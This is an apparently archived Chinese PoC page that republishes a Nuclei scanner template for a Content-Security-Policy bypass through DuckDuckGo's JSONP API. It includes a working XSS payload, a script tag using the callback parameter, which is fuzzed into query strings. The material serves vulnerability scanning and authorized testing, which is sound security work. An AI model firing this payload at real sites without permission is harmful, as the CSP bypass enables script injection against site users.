---
title: 'duckduckgo-api-csp-bypass: Content-Security-Policy Bypass - DuckDuckGo API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: DuckDuckGo API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/duckduckgo-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/3afuSWzfkb0OSRrjZxVETg8w8CS9raZolWmVB2ryTpAV83qzxUekl_DrGAyzT99N_WsyuLYwNXSG_7mYvEeX2EavkJoc1_yGeWiaWWHdphnrp3F7sKiwyuQ2
references:
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://hackerone.com/reports/395734
- https://duckduckgo.com/duckduckgo-help-pages/privacy/content-security-policy-reports
---

# duckduckgo-api-csp-bypass: Content-Security-Policy Bypass - DuckDuckGo API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3afuSWzfkb0OSRrjZxVETg8w8CS9raZolWmVB2ryTpAV83qzxUekl_DrGAyzT99N_WsyuLYwNXSG_7mYvEeX2EavkJoc1_yGeWiaWWHdphnrp3F7sKiwyuQ2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DuckDuckGo API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: duckduckgo-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - DuckDuckGo API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,duckduckgo-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "duckduckgo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: duckduckgo_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.duckduckgo.com/?q=x&callback=alert&format=json"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "duckduckgo_api_csp_xss == true"
# digest: 4a0a00473045022100dcfbdee005b52f2f3c2bb480be1178c8c0111d91f0d5537551ab978c2b32eaea02205438a56c4566e996e6bb6a886a067a0de70ec414d5c0d419a9680bcbed8bd833:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_duckduckgo-api-csp-bypass-content-security-policy-bypass-duckduckgo-api.yaml`](../../pocs/2025/2025_duckduckgo-api-csp-bypass-content-security-policy-bypass-duckduckgo-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/duckduckgo-api-csp-bypass.yaml
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://hackerone.com/reports/395734
- https://duckduckgo.com/duckduckgo-help-pages/privacy/content-security-policy-reports
